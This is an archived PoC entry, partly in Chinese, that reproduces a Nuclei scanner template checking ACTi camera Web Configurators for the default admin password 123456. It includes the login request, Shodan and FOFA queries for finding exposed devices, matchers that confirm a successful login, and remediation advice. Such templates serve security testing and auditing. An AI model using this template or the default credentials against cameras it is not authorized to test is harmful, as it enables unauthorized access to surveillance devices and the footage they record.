---
title: 'acti-web-configurator-default-login: ACTi Web Configurator - Default Login'
cve: ''
severity: 高危
type: ''
vendor: acti
product: camera_firmware
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/acti/acti-web-configurator-default-login.yaml
biupoc_url: https://poc.biu.life/ti/jCPhuO90mwQIul6dbUmpjKAxdAyKVoDyGr12_0PGh9NDtDWEcmnRrVtCznsRY4sAg47X4Yc1bgeVmqxN5k1BYk_mDLmlUs0vc2ldHlymYgb6huI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/acti/acti-web-configurator-default-login.yaml
---

# acti-web-configurator-default-login: ACTi Web Configurator - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jCPhuO90mwQIul6dbUmpjKAxdAyKVoDyGr12_0PGh9NDtDWEcmnRrVtCznsRY4sAg47X4Yc1bgeVmqxN5k1BYk_mDLmlUs0vc2ldHlymYgb6huI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：camera_firmware
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

ACTi camera Web Configurator accepts default administrator credentials when the factory password has not been changed. This template checks the admin and Admin accounts with the default password 123456.

## PoC

```yaml
id: acti-web-configurator-default-login

info:
  name: ACTi Web Configurator - Default Login
  author: mr-pmillz
  severity: high
  description: |
    ACTi camera Web Configurator accepts default administrator credentials when the factory password has not been changed. This template checks the admin and Admin accounts with the default password 123456.
  impact: |
    An attacker can access the camera's administrative interface and view or change camera settings.
  remediation: |
    Change the default administrator password and restrict access to the camera's management interface to trusted hosts.
  reference:
    - https://download.acti.com/?id=20834
    - https://download.acti.com/?id=23774
  classification:
    cwe-id: CWE-1392
  metadata:
    vendor: acti
    product: camera_firmware
    shodan-query: 'http.title:"Web Configurator" http.html:"ACTi"'
    fofa-query: 'app="ACTi-视频监控"'
  tags: default-login,default-credentials,acti,network-camera,camera

http:
  - raw:
      - |
        GET /cgi-bin/system?USER={{username}}&PWD={{password}}&LOGIN&CHANNEL=1&SYSTEM_INFO HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    payloads:
      username:
        - admin
        - Admin
      password:
        - "123456"
    attack: clusterbomb

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "LOGIN='1'"

      - type: status
        status:
          - 200
# digest: 490a0046304402206f5795cbc011f468440c65e6101748241fe3320b815ea1bfb7b63c6c18bd759d02205d7b2aab2b63a2ff23381d98aebc7ebab2a8314249c08aab1b6a0063d6daf2b8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_acti-web-configurator-default-login-acti-web-configurator-default-login.yaml`](../../pocs/2026/2026_acti-web-configurator-default-login-acti-web-configurator-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/acti/acti-web-configurator-default-login.yaml
